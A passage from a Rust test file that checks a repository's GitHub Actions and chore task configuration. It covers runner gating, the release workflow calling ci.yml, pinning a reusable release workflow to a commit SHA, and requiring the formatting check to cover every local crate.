        if path.extension().and_then(|ext| ext.to_str()) != Some("yml") {
            continue;
        }
        let file = path.file_name().unwrap().to_string_lossy().into_owned();
        let text = read_or_panic(&path);
        let document = load_document(&text, &path);
        let jobs = field(&document, "jobs")
            .and_then(Yaml::as_mapping)
            .unwrap_or_else(|| panic!("{file} has no jobs"));
        for (key, body) in jobs.iter() {
            let name = key.as_str().expect("a job ID is a string");
            if let Some(uses) = field(body, "uses").and_then(Yaml::as_str) {
                // release.yml's gate calls THIS repository's ci.yml, whose
                // every job takes its runner from its own gate job: the
                // rule this checks holds inside the called workflow, so the
                // call needs no pinned core commit of its own.
                if uses == "./.github/workflows/ci.yml" {
                    assert_eq!(
                        file, "release.yml",
                        "{file} jobs.{name} calls this repository's ci.yml; only the release gate does"
                    );
                    continue;
                }
                // keep-chore.yml has no runner choice of its own: core's
                // workflow runs one job per platform on GitHub-hosted
                // ubuntu-latest and macos-latest. The documented caller names
                // @latest (rust-fs-core#658) and its guard refuses a pinned
                // ref, so this exact call is allowed only there.
                if uses == "antimatter-studios/rust-fs-core/.github/workflows/keep-chore.yml@latest"
                {
                    assert_eq!(
                        file, "keep-chore.yml",
                        "{file} jobs.{name} calls core's keep-chore workflow; only keep-chore.yml does"
                    );
                    continue;
                }
                assert!(
                    uses.starts_with("antimatter-studios/rust-fs-core/.github/workflows/")
                        && GATED_CORE_WORKFLOWS
                            .iter()
                            .any(|commit| uses.ends_with(&format!("@{commit}"))),
                    "{file} jobs.{name} must call a rust-fs-core workflow whose jobs are gated"
                );
                continue;
            }
            let runs_on = field(body, "runs-on").and_then(Yaml::as_str);
            if name.ends_with("-gate") {
                assert_eq!(
                    runs_on,
                    Some(FORK_GATE_RUNS_ON),
                    "{file} jobs.{name} must run on the gate runner for non-fork runs and route a fork head to GitHub-hosted ubuntu-24.04"
                );
                let steps = steps_of(body, name);
                assert!(!steps.is_empty(), "{file} jobs.{name} has no pick step");
                // Linux classes, and the Windows ones the cli-windows jobs
                // ask for (the release zip is tested where it runs).
                for step in steps {
                    let run = run_of(step);
                    let class = run.strip_prefix("runner-gate pick ").unwrap_or_else(|| {
                        panic!("{file} jobs.{name} must only pick a runner, not run {run:?}")
                    });
                    assert!(
                        class.starts_with("linux-") || class.starts_with("windows-"),
                        "{file} jobs.{name} must only pick a Linux or Windows runner"
                    );
                    assert_eq!(
                        condition_of(step),
                        FORK_PICK_IF,
                        "{file} jobs.{name} must skip the self-hosted pick for a fork head"
                    );
                }
                let class = run_of(&steps[0])
                    .strip_prefix("runner-gate pick ")
                    .expect("the pick class was checked above");
                let fallback = hosted_fallback(class);
                assert_eq!(
                    field(body, "outputs")
                        .and_then(|outputs| field(outputs, "runner"))
                        .and_then(Yaml::as_str),
                    Some(format!("${{{{ steps.pick.outputs.runner || '{fallback}' }}}}").as_str()),
                    "{file} jobs.{name} must default its runner output to {fallback} when the pick is skipped"
                );
                continue;
            }
            // The one decision job comes before any gate, on a hosted runner:
            // the gate runner refuses a job not named `<work job>-gate`.
            if name == RUN_PIPELINE {
                assert_eq!(runs_on, Some("ubuntu-latest"), "{file} jobs.{name}");
                continue;
            }
            let gate_name = format!("{name}-gate");
            let gate = job(&document, &gate_name, &path);
            assert!(
                needs_of(body).contains(&gate_name),
                "{file} jobs.{name} must need {gate_name}"
            );
            assert_eq!(
                field(gate, "if").and_then(Yaml::as_str),
                gate_condition(name, body).as_deref(),
                "{file} jobs.{gate_name} must carry the same condition as jobs.{name}"
            );
            assert!(
                runs_on.is_some_and(|label| {
                    label.starts_with(&format!("${{{{ needs.{gate_name}.outputs"))
                }),
                "{file} jobs.{name} must take its runner from {gate_name}, not from {runs_on:?}"
            );
            gated_jobs += 1;
        }
    }
    assert!(
        gated_jobs >= 18,
        "found {gated_jobs} gated jobs in every workflow; ci.yml alone has 12"
    );
}

#[test]
fn the_pr_gate_builds_fixtures_once_in_the_harness_vm_and_tests_both_architectures_through_chore() {
    let path = workflow_path("ci.yml");
    let text = read_or_panic(&path);
    let document = load_document(&text, &path);

    // jobs.test — x86_64, where GitHub gives us KVM, so the oracles and
    // the kernel tests can run at all.
    let test = job(&document, "test", &path);
    assert_unconditional(test, "test", "ci.yml");
    assert_eq!(
        field(
            &steps_of(job(&document, "test-gate", &path), "test-gate")[0],
            "run"
        )
        .and_then(Yaml::as_str),
        Some("runner-gate pick linux-x64-kvm"),
        "jobs.test must ask the gate for an x86_64 KVM runner: the oracle tools and the \
         kernel oracles run in a VM"
    );
    assert!(
        needs_of(test).iter().any(|n| n == "fixtures"),
        "jobs.test must need jobs.fixtures, whose artifact it tests against"
    );
    let steps = steps_of(test, "test");
    for task in ["tools", "lint", "test"] {
        assert!(
            runs_chore(steps, task),
            "jobs.test does not run `chore {task}`"
        );
    }
    assert!(
        steps
            .iter()
            .any(|step| run_of(step).contains("ci-setup-linux.sh")),
        "jobs.test must set the VM host up with the harness's ci-setup-linux.sh: every \
         oracle tool call and every kernel mount happens in that VM"
    );
    assert!(
        steps
            .iter()
            .any(|step| is_artifact_step(step, "download-artifact", "fixtures")),
        "jobs.test must download the `fixtures` artifact the fixtures job built"
    );
    // NOTHING INSTALLS THE ORACLE TOOLS ON THE RUNNER, and the job proves
    // it rather than claiming it.
    assert!(
        steps.iter().all(|step| !run_of(step).contains("e2fsprogs")),
        "jobs.test must not install e2fsprogs on the runner: the tools live in the VM"
    );
    let debugger = ["debug", "fs"].concat();
    assert!(
        steps
            .iter()
            .any(|step| run_of(step).contains(&debugger) && run_of(step).contains("::error::")),
        "jobs.test must make the runner's own oracle tools UNUSABLE before the tests \
         run — they cannot be uninstalled, they are essential — so that a green run is \
         evidence every call went to the guest rather than a claim that it did"
    );

    // jobs.test-arm64 — the architecture the driver ships on, on a runner
    // with no KVM: the tiers that need no VM.
    let arm = job(&document, "test-arm64", &path);
    assert_unconditional(arm, "test-arm64", "ci.yml");
    assert_eq!(
        field(
            &steps_of(job(&document, "test-arm64-gate", &path), "test-arm64-gate")[0],
            "run"
        )
        .and_then(Yaml::as_str),
        Some("runner-gate pick linux-arm64"),
        "jobs.test-arm64 must ask the gate for an arm64 runner"
    );
    let arm_steps = steps_of(arm, "test-arm64");
    for task in ["lint", "test:unit", "test:images"] {
        assert!(
            runs_chore(arm_steps, task),
            "jobs.test-arm64 does not run `chore {task}`"
        );
    }
    for step in arm_steps {
        let run = run_of(step);
        assert!(
            !run.contains("qemu-system-") && !run.contains("ci-setup-linux.sh"),
            "GitHub's arm64 runners have no KVM, so jobs.test-arm64 must not start a VM: \
             {run:?}"
        );
    }

    // jobs.guest-smoke — the guest boots, and this repository's guest
    // tooling answers, in ONE job. The whole suite built and run INSIDE the
    // guest (`chore test:vm`) is NOT in CI: every test in it already runs in
    // the jobs above, so a second in-guest run repeated them, and a macOS
    // developer runs it themselves. What CI keeps is the thin check that the
    // in-guest path itself still works.
    assert!(
        field(&document, "jobs")
            .and_then(|jobs| field(jobs, "suite-in-vm"))
            .is_none(),
        "jobs.suite-in-vm is not a job in ci.yml: the in-guest suite runs no test \
         the jobs above do not"
    );
    assert!(
        !workflow_path("guest-suite.yml").exists(),
        "guest-suite.yml is gone: the whole suite in the guest is a macOS \
         developer's own run (`chore test:vm`), and jobs.guest-smoke is what CI \
         keeps of the in-guest path"
    );
    let smoke = job(&document, "guest-smoke", &path);
    assert_unconditional_or_skipped_for_documentation(smoke, "guest-smoke", "ci.yml");
    assert_eq!(
        field(smoke, "if")
            .and_then(Yaml::as_str)
            .map(without_draft_guard),
        Some(
            "needs.changes.outputs.profile == 'full' \
             && needs.changes.outputs.code == 'true'"
        ),
        "jobs.guest-smoke must run only for a code change that needs the full \
         pipeline, like the fixtures and the suites"
    );
    assert_eq!(
        field(
            &steps_of(
                job(&document, "guest-smoke-gate", &path),
                "guest-smoke-gate"
            )[0],
            "run"
        )
        .and_then(Yaml::as_str),
        Some("runner-gate pick linux-x64-kvm"),
        "jobs.guest-smoke must ask the gate for a KVM runner"
    );
    let smoke_steps = steps_of(smoke, "guest-smoke");
    assert!(
        runs_chore(smoke_steps, "siblings"),
        "jobs.guest-smoke must check the harness out with `chore siblings`"
    );
    assert!(
        runs_chore(smoke_steps, "guest-smoke"),
        "jobs.guest-smoke must run `chore guest-smoke`, which boots the guest \
         and fails naming the check that stopped answering"
    );
    assert!(
        !smoke_steps
            .iter()
            .any(|step| chore_invocations(run_of(step))
                .iter()
                .any(|task| task == "test:vm")),
        "jobs.guest-smoke must not run `chore test:vm`: the suite in the guest \
         runs every test the jobs above run"
    );
    assert!(
        smoke_steps
            .iter()
            .any(|step| run_of(step).contains("ci-setup-linux.sh")),
        "jobs.guest-smoke must set the VM host up with the harness's ci-setup-linux.sh"
    );
    assert!(
        smoke_steps.iter().any(|step| is_artifact_step(
            step,
            "upload-artifact",
            "tier-logs-guest-smoke"
        )),
        "jobs.guest-smoke must keep its tier log as an artifact, or the detail dies \
         with the runner"
    );

    // jobs.fixtures
    let fixtures = job(&document, "fixtures", &path);
    assert_unconditional_or_skipped_for_documentation(fixtures, "fixtures", "ci.yml");
    assert_eq!(
        field(
            &steps_of(job(&document, "fixtures-gate", &path), "fixtures-gate")[0],
            "run"
        )
        .and_then(Yaml::as_str),
        Some("runner-gate pick linux-x64-kvm"),
        "jobs.fixtures must ask the gate for an x86_64 KVM runner"
    );
    let steps = steps_of(fixtures, "fixtures");
    let setup = steps
        .iter()
        .position(|step| run_of(step).contains("ci-setup-linux.sh"))
        .unwrap_or_else(|| {
            panic!("jobs.fixtures must set the VM host up with the harness's ci-setup-linux.sh")
        });
    let build = steps
        .iter()
        .position(|step| {
            chore_invocations(run_of(step))
                .iter()
                .any(|t| t == "fixtures")
        })
        .unwrap_or_else(|| panic!("jobs.fixtures must run `chore fixtures`"));
    assert!(
        setup < build,
        "jobs.fixtures must set up the VM host before `chore fixtures` needs it"
    );
    assert!(
        steps
            .iter()
            .any(|step| is_artifact_step(step, "upload-artifact", "fixtures")),
        "jobs.fixtures must upload the images as the `fixtures` artifact"
    );

    // jobs.unit
    let unit = job(&document, "unit", &path);
    assert_unconditional(unit, "unit", "ci.yml");
    assert!(
        runs_chore(steps_of(unit, "unit"), "test:unit"),
        "jobs.unit must run `chore test:unit`"
    );

    // jobs.ci-ok
    let ci_ok = job(&document, "ci-ok", &path);
    assert_eq!(
        field(ci_ok, "if").and_then(Yaml::as_str),
        Some("always()"),
        "jobs.ci-ok must report on every event, a draft's included: GitHub reads a skipped \
         required check as passing"
    );
    let mut others: Vec<String> = field(&document, "jobs")
        .map(keys_of)
        .unwrap_or_default()
        .into_iter()
        .filter(|name| name != "ci-ok")
        .collect();
    let mut needed = needs_of(ci_ok);
    others.sort();
    needed.sort();
    assert_eq!(
        needed, others,
        "jobs.ci-ok must need exactly every other job in ci.yml: a job it does not wait \
         on can fail under a green required check"
    );

    // chores.yml
    let chores_path = manifest_dir().join("chores.yml");
    let tasks = parse_chores(&read_or_panic(&chores_path));
    let task = |name: &str| {
        tasks
            .get(name)
            .unwrap_or_else(|| panic!("chores.yml has no `{name}` task"))
    };
    // `test` chooses between the native run and the in-guest one; the
    // native side is what the gate on a Linux runner executes.
    let dispatcher = task("test");
    assert!(
        !carries_any(&dispatcher.keys, &NON_GATING_TASK_KEYS),
        "chores.yml `test` must never be skipped as up to date or allowed to fail"
    );
    assert!(
        dispatcher.cmds.iter().any(|cmd| matches!(
            cmd,
            ChoreCmd::Shell { command, .. } if command.contains("test:vm")
        )),
        "chores.yml `test` must fall to `test:vm` on a host that is not Linux, so the \
         Linux tests always run on Linux"
    );
    let test_task = task("test:native");
    assert!(
        !carries_any(&test_task.keys, &NON_GATING_TASK_KEYS),
        "chores.yml `test` must never be skipped as up to date or allowed to fail"
    );
    let subtasks: Vec<&str> = test_task
        .cmds
        .iter()
        .filter_map(|cmd| match cmd {
            ChoreCmd::Task { keys, name } if !carries_any(keys, &NON_GATING_CMD_KEYS) => {
                Some(name.as_str())
            }
            _ => None,
        })
        .collect();
    for subtask in [
        "test:unit",
        "test:oracle",
        "test:kernel",
        "test:lwext4",
        "check:native",
        "test:suite",
        "test:scripts",
    ] {
        assert!(
            subtasks.contains(&subtask),
            "chores.yml `test:native` must run `task: {subtask}`; it runs {subtasks:?}"
        );
    }
    // Spelled in two pieces so this file does not name the fixture
    // directory: scripts/test-targets.sh would otherwise count it as a
    // test that needs fixtures and leave it out of `chore test:unit`.
    let fixtures_check = ["test-", "disks/build-fixtures.sh --check"].concat();
    let commands = chore_gating_commands(&tasks, "check:native", &mut Vec::new());
    for check in ["scripts/tools.sh --check", fixtures_check.as_str()] {
        assert!(
            commands.iter().any(|c| c.trim() == check),
            "chores.yml `test:native` must run `{check}` first, so a missing tool or fixture fails \
             once, naming the task that provides it; it runs {commands:?}"
        );
    }
    let commands = chore_gating_commands(&tasks, "test:suite", &mut Vec::new());
    assert!(
        commands.iter().any(|c| {
            let as_cargo = c.replace(TEST_WRAPPER, "cargo test");
            as_cargo.contains("cargo test")
                && as_cargo.contains("--profile test-opt")
                && as_cargo.matches("test-targets.sh").count() == 1
                && as_cargo
                    .trim_end()
                    .ends_with("$(scripts/test-targets.sh rest)")
        }),
        "chores.yml `test:native` must run every suite its other tiers do not, in the test-opt \
         profile; it runs {commands:?}"
    );
    assert!(
        chore_gating_commands(&tasks, "lint", &mut Vec::new())
            .iter()
            .any(|command| command.trim()
                == "cargo clippy --locked --workspace --all-targets --features cli,ffi -- -D warnings"),
        "chores.yml `lint` must run `cargo clippy --locked --workspace --all-targets --features cli,ffi \
         -- -D warnings`: without the feature the command-line tools are not linted at all"
    );
}

/// THE RELEASE RE-TESTS BY CALLING THE BRANCH GATE.
///
/// What stood in `release.yml` was a copy of the gate: the package install,
/// the harness guest setup, the virtiofsd action, the box cache, `chore
/// tools`, `chore fixtures`, `chore lint` and `chore test`, beside a
/// Swatinem cache the rest of CI does not use. Two copies of one gate
/// drift, and this was the copy nobody ran on an ordinary change -- a tag is
/// the first time it runs, which is the worst time to find out it differs.
///
/// On a tag the tree has already passed `ci.yml` on main, so `gate` calls
/// it at the tag's commit and the re-test is the one definition. The tag
/// check stays, as its own small job, because a tag that disagrees with the
/// manifest would publish a version nobody asked for. Nothing ships -- the
/// crates.io upload, the command-line tarballs -- unless the gate passed.
///
/// A TAG STARTS `ci.yml` ONCE, and that run is the call: `ci.yml` carries
/// `workflow_call:` and no `push: tags:`, so no second run of the same
/// jobs starts on the same commit, under a run nothing reads.
///
/// None of the scripts the harness replaced may come back: the native sudo
/// generator, the in-repo VM builder and e2fsck runner, and the in-repo VM
/// wrapper are deleted, and a step naming one fails on a tag, after the
/// version is committed to.
#[test]
fn the_release_gate_is_the_ci_workflow_itself() {
    let path = workflow_path("release.yml");
    let text = read_or_panic(&path);
    let document = load_document(&text, &path);
    let gate = job(&document, "ci", &path);
    let uses = field(gate, "uses")
        .and_then(Yaml::as_str)
        .unwrap_or_else(|| panic!("release jobs.gate must call ci.yml with `uses:`"));
    assert_eq!(
        uses, "./.github/workflows/ci.yml",
        "release jobs.gate must call this repository's ci.yml, not a copy of its steps"
    );
    assert!(
        field(gate, "steps").is_none(),
        "release jobs.gate carries steps of its own: the re-test is the gate itself"
    );
    // The cheap release-specific check first: a tag that disagrees with the
    // manifest stops before the re-test, not after it.
    assert!(
        needs_of(gate).iter().any(|n| n == "verify-tag"),
        "release jobs.gate must need jobs.verify-tag: a tag that disagrees with the manifest \
         stops before the re-test"
    );

    // A job can only call a workflow that declares itself callable.
    let ci = workflow_path("ci.yml");
    let ci_text = read_or_panic(&ci);
    let ci_document = load_document(&ci_text, &ci);
    let on =
        field(&ci_document, "on").unwrap_or_else(|| panic!("{} has no `on:` block", ci.display()));
    assert!(
        field(on, "workflow_call").is_some(),
        "ci.yml must declare `workflow_call:`, or release.yml's call cannot resolve"
    );

    // AND A TAG STARTS IT ONCE. A `push: tags:` trigger here would run the
    // same jobs a second time, on the same commit, beside the release's call.
    assert!(
        field(on, "push")
            .and_then(|push| field(push, "tags"))
            .is_none(),
        "ci.yml triggers on tags itself, so a tag runs the whole gate twice: \
         release.yml's call is the tag's run of this workflow"
    );

    // THE TAG CHECK STAYS, and it is a step rather than prose: the tag is
    // the version (rust-fs-core#452), so it refuses a ref that is not one.
    let verify = job(&document, "verify-tag", &path);
    assert!(
        steps_of(verify, "verify-tag")
            .iter()
            .any(|step| run_of(step).contains("not a vX.Y.Z tag")),
        "release jobs.verify-tag no longer refuses a ref that is not a vX.Y.Z tag"
    );

    // NOTHING ELSE RE-TESTS, and nothing else boots a guest or installs
    // chore: a step outside `gate` is the copy coming back.
    let jobs = field(&document, "jobs")
        .and_then(Yaml::as_mapping)
        .unwrap_or_else(|| panic!("{} has no jobs", path.display()));
    for (name, body) in jobs.iter() {
        let name = name.as_str().unwrap_or("?");
        for step in field(body, "steps")
            .and_then(Yaml::as_sequence)
            .into_iter()
            .flatten()
        {
            let run = run_of(step);
            if name != "ci" {
                assert!(
                    !chore_invocations(run)
                        .iter()
                        .any(|t| t == "test" || t == "fixtures"),
                    "release.yml jobs.{name} runs `chore test` or `chore fixtures`: the re-test \
                     is jobs.gate's call to ci.yml: {run:?}"
                );
                assert!(
                    !run.contains("ci-setup-linux.sh"),
                    "release.yml jobs.{name} sets the harness guest up itself, which only the \
                     called gate does now: {run:?}"
                );
            }
            for deleted in [
                "build-ext4-feature-images",
                "_vm-builder",
                "vm-e2fsck",
                "scripts/vm.sh",
            ] {
                assert!(
                    !run.contains(deleted),
                    "release.yml jobs.{name} runs `{deleted}`, which is deleted: {run:?}"
                );
            }
        }
    }
    // The chore install went with the copy: the called gate installs it for
    // the run, with the env ci.yml declares.
    assert!(
        !text.contains("ci-install-chore.sh"),
        "release.yml installs chore of its own again: `gate` calls ci.yml, which installs it"
    );
    // And so did the guest's resource profile: it sized the harness guest
    // this workflow booted for the test job, and no job here boots one now.
    let mut envs = vec![field(&document, "env")];
    for (_, body) in jobs.iter() {
        envs.push(field(body, "env"));
    }
    for env in envs.into_iter().flatten() {
        assert!(
            field(env, "FLTH_RESOURCE_PROFILE").is_none(),
            "release.yml sets the harness guest's resource profile, which only the called \
             gate declares now, in ci.yml's env"
        );
    }

    // Every job that waits on the re-test waits on it under its new name --
    // the crates.io upload, the runner gate it picks from, and the call to
    // core's release-cli workflow that packages the command-line tarballs.
    for shipping in ["publish", "publish-gate", "cli"] {
        assert!(
            needs_of(job(&document, shipping, &path))
                .iter()
                .any(|n| n == "ci"),
            "release jobs.{shipping} must need jobs.gate: nothing ships untested"
        );
    }
}

/// The reusable workflow that packages, attests and attaches the release
/// tarball for every repository in the family.
const CORE_RELEASE_CLI: &str = "antimatter-studios/rust-fs-core/.github/workflows/release-cli.yml";

/// THE RELEASE TARBALL IS PACKAGED BY RUST-FS-CORE, NOT BY A COPY HERE
/// (#481). Every repository once carried its own `package-cli` matrix,
/// attest-and-attach job and `scripts/package-cli.sh`, and the copies
/// drifted. `release.yml` now calls core's `release-cli.yml` from one job,
/// `cli`, and keeps none of them.
///
/// The call is pinned to a commit SHA, not a tag: the called workflow runs
/// with this repository's `contents: write`, and a tag is a pointer its
/// owner can move. Its `core-ref` is the tag `chores.yml` pins the sibling
/// to, and its `toolchain` the one `rust-toolchain.toml` pins, so the
/// tarball is built from the same sources the gate tested. And it ships
/// only after `test` passed and the crate is on crates.io.
#[test]
fn the_release_tarball_is_packaged_by_core_release_cli_workflow_at_a_pinned_sha() {
    let root = manifest_dir();
    let path = workflow_path("release.yml");
    let text = read_or_panic(&path);
    let document = load_document(&text, &path);

    let cli = job(&document, "cli", &path);
    let uses = field(cli, "uses")
        .and_then(Yaml::as_str)
        .unwrap_or_else(|| panic!("release jobs.cli must call {CORE_RELEASE_CLI} with `uses:`"));
    let (workflow, sha) = uses
        .split_once('@')
        .unwrap_or_else(|| panic!("release jobs.cli calls {uses:?}, with no `@<sha>`"));
    assert_eq!(
        workflow, CORE_RELEASE_CLI,
        "release jobs.cli must call rust-fs-core's release-cli workflow"
    );
    assert!(
        sha.len() == 40
            && sha
                .bytes()
                .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b)),
        "release jobs.cli calls {CORE_RELEASE_CLI} at {sha:?}, which is not a 40-hex commit SHA: \
         a tag can be moved under a job that holds a write token"
    );

    let with =
        field(cli, "with").unwrap_or_else(|| panic!("release jobs.cli passes no `with:` inputs"));
    let input = |name: &str| {
        field(with, name)
            .and_then(Yaml::as_str)
            .unwrap_or_else(|| panic!("release jobs.cli passes no `{name}` input"))
            .to_string()
    };
    let core_pin = am_fs_core_versions_declared(&read_or_panic(&root.join("chores.yml")))
        .into_iter()
        .next()
        .map(|(_, v)| v)
        .expect("chores.yml declares the rust-fs-core pin");
    assert_eq!(
        input("core-ref"),
        core_pin,
        "release jobs.cli must name the same rust-fs-core ref chores.yml pins (`latest`)"
    );
    let toolchain = read_or_panic(&root.join("rust-toolchain.toml"))
        .lines()
        .find_map(|line| quoted_value_after(line.trim(), "channel"))
        .expect("rust-toolchain.toml names its channel");
    assert_eq!(
        input("toolchain"),
        toolchain,
        "release jobs.cli must build with the toolchain rust-toolchain.toml pins"
    );

    let permissions =
        field(cli, "permissions").unwrap_or_else(|| panic!("release jobs.cli grants nothing"));
    for grant in ["contents", "id-token", "attestations"] {
        assert_eq!(
            field(permissions, grant).and_then(Yaml::as_str),
            Some("write"),
            "release jobs.cli must grant `{grant}: write`, which the attach job needs"
        );
    }
    let needs = needs_of(cli);
    for needed in ["ci", "publish"] {
        assert!(
            needs.iter().any(|n| n == needed),
            "release jobs.cli must need jobs.{needed}: nothing ships untested or unpublished"
        );
    }

    // No copy of what core now does is left behind.
    for copy in [
        "scripts/package-cli.sh",
        "tests/scripts/test-package-cli.sh",
    ] {
        assert!(
            !root.join(copy).exists(),
            "{copy} is a local copy of rust-fs-core's packaging; delete it"
        );
    }
    let jobs = field(&document, "jobs")
        .and_then(Yaml::as_mapping)
        .unwrap_or_else(|| panic!("{} has no jobs", path.display()));
    for (name, body) in jobs.iter() {
        let name = name.as_str().unwrap_or("?");
        assert!(
            !["package-cli", "release"].contains(&name),
            "release.yml still has its own jobs.{name}; rust-fs-core's release-cli.yml packages \
             and attaches the tarball"
        );
        for step in field(body, "steps")
            .and_then(Yaml::as_sequence)
            .into_iter()
            .flatten()
        {
            let uses = field(step, "uses").and_then(Yaml::as_str).unwrap_or("");
            // The crate this job publishes is the one file a local
            // attestation may name: the tarballs are core's, so a step over
            // anything else is the copy this walk is about.
            let attests_the_crate = uses.contains("attest-build-provenance")
                && field(step, "with")
                    .and_then(|with| field(with, "subject-path"))
                    .and_then(Yaml::as_str)
                    == Some("target/package/*.crate");
            assert!(
                !run_of(step).contains("package-cli")
                    && (!uses.contains("attest-build-provenance") || attests_the_crate),
                "release.yml jobs.{name} packages or attests the tarball itself; \
                 rust-fs-core's release-cli.yml does that. The crate the publish \
                 job built is the one subject this workflow may attest"
            );
        }
    }
}

/// THE DISTINCTION THIS REPOSITORY NEEDS THAT A PORTED COPY WOULD MISS.
///
/// A workflow carrying a checking debug run under a name other than
/// `ci.yml` -- `release.yml`, in this repository's own case -- must not
/// satisfy the guard. `release.yml` does carry one: its `chore test`
/// runs `task: test:unit`, handshake and all, unconditionally. That is
/// exactly the near miss worth pinning, because it does not make
/// `ci.yml`'s own absence of one acceptable: `release.yml` triggers on a
/// version tag, too late to gate a merge.
#[test]
fn a_checking_debug_run_that_is_not_in_ci_yml_does_not_satisfy_this_guard() {
    let release_yml_shape = "\
jobs:
  release:
    steps:
      - run: EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --all-targets
";
    // This function only ever reads ci.yml in the real guard above; this
    // test pins that the PARSER itself would still count such a line if
    // handed the wrong file, so the guard's safety is coming from WHICH
    // FILE it opens -- a fact worth being explicit about, since a future
    // edit that widened the scan to every workflow would silently stop
    // catching this repository's actual defect.
    assert_eq!(
        checking_debug_runs(release_yml_shape),
        vec!["- run: EXPECT_OVERFLOW_CHECKS=1 cargo test --locked --all-targets".to_string()],
        "the parser itself would count this line -- the guard's correctness \
         depends on scanning ci.yml and ci.yml alone, not on the parser \
         refusing this shape"
    );

    // And release.yml's actual shape: the same run, one `chore test` away,
    // in a workflow that triggers on a tag. The resolver finds the run --
    // so the chore indirection is not what refuses it -- and the gating
    // walk refuses it for the trigger alone.
    let release_yml_via_chore = "\
on:
  push:
    tags: ['v*.*.*']
jobs:
  test:
    steps:
      - run: chore test
";
    let chores = "\
tasks:
  test:
    cmds:
      - task: test:unit
      - scripts/test.sh --locked --release
  test:unit:
    cmds:
      - 'EXPECT_OVERFLOW_CHECKS=1 scripts/test.sh --locked --lib'
";
    let tasks = parse_chores(chores);
    assert_eq!(
        chore_checking_debug_runs(&tasks, "test", &mut Vec::new()).len(),
        1,
        "the resolver itself would find the run behind `chore test`"
    );
    assert!(
        gating_checking_debug_runs_via_chore(release_yml_via_chore, chores).is_empty(),
        "a workflow that runs on a tag gates no merge, however its task resolves"
    );
    assert_eq!(
        gating_checking_debug_runs_via_chore(
            &release_yml_via_chore.replace("  push:\n    tags: ['v*.*.*']\n", "  pull_request:\n"),
            chores
        )
        .len(),
        1,
        "control: the same steps on pull_request do gate"
    );
}

/// The words of every `cargo fmt` run in `command`, from `fmt` onward.
///
/// A toolchain selector (`cargo +nightly fmt`) is not a subcommand, and
/// anything after a bare `--` is rustfmt's, not cargo's, so it is cut:
/// `cargo fmt --check -- --all` does not select every package.
fn cargo_fmt_runs(command: &str) -> Vec<Vec<String>> {
    cargo_runs(command, "fmt")
        .into_iter()
        .map(|(cargo, _)| cargo)
        .collect()
}

/// Every `cargo <subcommand>` run in `command`, as `(cargo's words from
/// the subcommand onward, the words after a bare `--`)`. The second half
/// belongs to the tool the subcommand drives -- rustfmt, or clippy's
/// lint flags -- and never selects a package.
fn cargo_runs(command: &str, subcommand: &str) -> Vec<(Vec<String>, Vec<String>)> {
    let mut runs = Vec::new();
    for raw in command.lines() {
        let line = raw.trim_start();
        if line.starts_with('#') {
            continue;
        }
        let line = line.split(" #").next().unwrap_or(line);
        for words in shell_commands(line) {
            let mut words = words
                .into_iter()
                .skip_while(|w| w.contains('=') && !w.starts_with('-'));
            let Some(program) = words.next() else {
                continue;
            };
            if program != "cargo" && !program.ends_with("/cargo") {
                continue;
            }
            let mut rest = words.skip_while(|w| w.starts_with('+'));
            if rest.next().as_deref() != Some(subcommand) {
                continue;
            }
            let rest: Vec<String> = rest.collect();
            let split = rest.iter().position(|w| w == "--").unwrap_or(rest.len());
            let cargo = std::iter::once(subcommand.to_string())
                .chain(rest[..split].iter().cloned())
                .collect();
            let tool = rest.get(split + 1..).unwrap_or_default().to_vec();
            runs.push((cargo, tool));
        }
    }
    runs
}

/// The gating shell commands chore runs for `task`, following `task:`
/// items down. A task or item chore may skip, or whose failure it
/// discards, contributes nothing -- as in [`chore_checking_debug_runs`],
/// and a task that does not exist is a panic for the same reason.
fn chore_gating_commands(
    tasks: &std::collections::BTreeMap<String, ChoreTask>,
    task: &str,
    path: &mut Vec<String>,
) -> Vec<String> {
    if path.iter().any(|on_path| on_path == task) {
        return Vec::new();
    }
    let Some(body) = tasks.get(task) else {
        panic!(
            "`chore {task}` names no task in chores.yml. Its tasks: {:?}",
            tasks.keys().collect::<Vec<_>>()
        );
    };
    if carries_any(&body.keys, &NON_GATING_TASK_KEYS) {
        return Vec::new();
    }
    path.push(task.to_string());
    let mut out = Vec::new();
    for cmd in &body.cmds {
        match cmd {
            ChoreCmd::Shell { keys, command } if !carries_any(keys, &NON_GATING_CMD_KEYS) => {
                out.push(command.clone());
            }
            ChoreCmd::Task { keys, name } if !carries_any(keys, &NON_GATING_CMD_KEYS) => {
                out.extend(chore_gating_commands(tasks, name, path));
            }
            _ => {}
        }
    }
    path.pop();
    out
}

/// The formatting check `chore lint` runs, as `(checks, missing_all)`:
/// every gating `cargo fmt --check`, and those among them that check
/// only the root package.
fn lint_fmt_checks(chores: &str) -> (Vec<String>, Vec<String>) {
    let tasks = parse_chores(chores);
    let mut checks = Vec::new();
    let mut missing_all = Vec::new();
    for command in chore_gating_commands(&tasks, "lint", &mut Vec::new()) {
        for run in cargo_fmt_runs(&command) {
            if !run.iter().any(|w| w == "--check") {
                continue;
            }
            let shown = format!("cargo {}", run.join(" "));
            if !run.iter().any(|w| w == "--all") {
                missing_all.push(shown.clone());
            }
            checks.push(shown);
        }
    }
    (checks, missing_all)
}

/// THE FORMATTING GATE COVERS EVERY CRATE IN THIS TREE (#367).
///
/// `tests/support` -- the oracle and verdict machinery every test
/// reaches its oracles through -- is a path dependency, not the root
/// package. `cargo fmt --check` checks the root package only, so that
/// crate sat unformatted on `main` with the gate green. `--all` is what
/// reaches local path dependencies. CI runs `chore lint`, so this reads
/// the task, not the workflow.
#[test]
fn the_lint_formatting_check_covers_every_local_crate() {
    let chores = read_or_panic(&manifest_dir().join("chores.yml"));
    let (checks, missing_all) = lint_fmt_checks(&chores);
    assert!(
        !checks.is_empty(),
        "`chore lint` runs no gating `cargo fmt --check`, so nothing checks formatting at all"
    );
    assert!(
        missing_all.is_empty(),
        "`chore lint` checks formatting without `--all`, which leaves every local path \
         dependency (tests/support) unchecked: {missing_all:?}"
    );
}

mod lint_fmt {
    use super::lint_fmt_checks;

    fn lint(cmds: &str) -> (Vec<String>, Vec<String>) {
        lint_fmt_checks(&format!("tasks:\n  lint:\n    cmds:\n{cmds}"))
    }

    #[test]
    fn a_check_of_the_root_package_only_is_refused() {
        let (checks, missing) = lint("      - cargo fmt --check\n");
        assert_eq!(checks, vec!["cargo fmt --check"]);
        assert_eq!(missing, vec!["cargo fmt --check"]);
    }

    #[test]
    fn a_check_of_every_package_is_accepted() {
